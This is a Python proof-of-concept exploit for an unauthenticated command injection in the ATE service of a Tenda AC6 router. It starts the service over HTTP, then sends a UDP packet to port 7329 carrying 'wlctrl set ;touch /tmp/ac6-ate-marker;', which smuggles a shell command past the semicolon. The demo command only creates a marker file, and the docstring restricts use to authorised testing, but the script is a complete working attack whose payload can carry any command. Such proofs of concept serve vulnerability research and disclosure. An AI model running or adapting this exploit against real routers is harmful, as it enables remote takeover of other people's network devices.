#!/usr/bin/env python3
"""Tenda AC6 V15.03.05.16 - unauthenticated command injection via the ATE service.

Starts ATE with a cookie-less HTTP request, then sends the UDP payload that runs a
shell command.  Only use against a device you own or are authorized to test.
"""
import socket
import sys
import urllib.request

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://192.168.0.1"
HOST = BASE.split("//")[-1].split(":")[0]
MARKER = "/tmp/ac6-ate-marker"


def start_ate():
    with urllib.request.urlopen(BASE + "/goform/ate", timeout=10) as r:
        print("start ATE:", r.status)


def send(payload):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(payload.encode(), (HOST, 7329))
    try:
        print("reply:", s.recvfrom(256)[0])
    except socket.timeout:
        print("reply: <timeout>")
    s.close()


if __name__ == "__main__":
    start_ate()
    send(f"wlctrl set ;touch {MARKER};")
